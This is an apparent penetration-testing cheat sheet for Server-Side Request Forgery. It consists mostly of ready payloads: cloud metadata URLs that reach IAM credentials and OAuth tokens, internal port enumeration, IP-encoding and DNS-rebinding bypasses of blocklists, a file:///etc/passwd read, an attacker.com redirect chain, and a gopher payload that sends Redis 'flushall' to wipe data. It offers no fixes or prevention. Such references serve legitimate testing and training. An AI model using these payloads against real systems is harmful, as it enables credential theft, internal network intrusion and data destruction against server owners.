# 🌐 Server-Side Request Forgery (SSRF)

## Overview

SSRF allows attackers to induce the server-side application to make HTTP requests to an arbitrary domain or IP address — including internal services not exposed to the internet.

---

## Basic Payloads

```
http://127.0.0.1/
http://localhost/
http://0.0.0.0/
http://[::1]/
http://169.254.169.254/  (AWS metadata)
http://metadata.google.internal/  (GCP metadata)
```

---

## Common Injection Points

- URL parameters: `?url=`, `?path=`, `?redirect=`, `?img=`, `?src=`
- Webhook configurations
- PDF/screenshot generation tools
- "Import from URL" features
- XML/SVG parsers with external entity support
- SSO / OAuth callback URLs
- API integrations

---

## Cloud Metadata Service Endpoints

### AWS EC2 IMDSv1
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
http://169.254.169.254/latest/user-data/
```

### AWS IMDSv2 (requires token)
```bash
# Step 1: Get token
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")

# Step 2: Use token
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/
```

### GCP Metadata
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```
*Requires header:* `Metadata-Flavor: Google`

### Azure IMDS
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```

---

## Internal Service Enumeration

```
http://127.0.0.1:22/       → SSH
http://127.0.0.1:25/       → SMTP
http://127.0.0.1:80/       → HTTP
http://127.0.0.1:443/      → HTTPS
http://127.0.0.1:3306/     → MySQL
http://127.0.0.1:5432/     → PostgreSQL
http://127.0.0.1:6379/     → Redis
http://127.0.0.1:8080/     → Dev server / mgmt panel
http://127.0.0.1:8500/     → Consul
http://127.0.0.1:9200/     → Elasticsearch
http://127.0.0.1:27017/    → MongoDB
```

---

## Bypass Techniques (IP Blacklist)

### Alternative IP Representations
```
http://2130706433/           → 127.0.0.1 (decimal)
http://0177.0.0.1/           → 127.0.0.1 (octal)
http://0x7f.0x0.0x0.0x1/    → 127.0.0.1 (hex)
http://0x7f000001/           → 127.0.0.1 (hex full)
http://127.1/                → 127.0.0.1 (short form)
http://127.0.1/
```

### DNS Rebinding
Use a domain that resolves to an internal IP (e.g., `nip.io`, custom DNS).

```
http://127.0.0.1.nip.io/
http://169.254.169.254.nip.io/
```

### URL Schemes
```
file:///etc/passwd
dict://127.0.0.1:6379/info
gopher://127.0.0.1:25/
sftp://127.0.0.1:22/
ldap://127.0.0.1:389/
```

### Redirect Chains
If the server follows redirects, host a redirect on your server:
```
http://attacker.com/redirect → http://169.254.169.254/
```

---

## Gopher Protocol for Service Exploitation

```
# Redis via Gopher (execute command)
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A

# SMTP via Gopher
gopher://127.0.0.1:25/_EHLO%20localhost
```

---

## Blind SSRF Detection

Use an OOB callback to confirm the vulnerability:

```
http://YOUR_BURP_COLLABORATOR.burpcollaborator.net/
http://YOUR_ID.canarytokens.com/
```

Set up a listener and monitor for DNS lookups or HTTP connections.

---

## Impact

1. **Internal network access** – Access admin panels, internal APIs
2. **Cloud metadata** – Steal IAM credentials → full AWS compromise
3. **Port scanning** – Discover internal infrastructure
4. **RCE** – Via vulnerable internal services (Redis, Memcached, etc.)
5. **Data exfiltration** – Read internal files via `file://`

---

## Tools

- **SSRFmap** – Automatic SSRF fuzzer
- **Gopherus** – Generate gopher payloads for SSRF
- **Interactsh** – OOB SSRF detection (open-source Burp Collaborator)

---

## References

- [PortSwigger SSRF Labs](https://portswigger.net/web-security/ssrf)
- [PayloadsAllTheThings - SSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
- [HackTricks - SSRF](https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery)
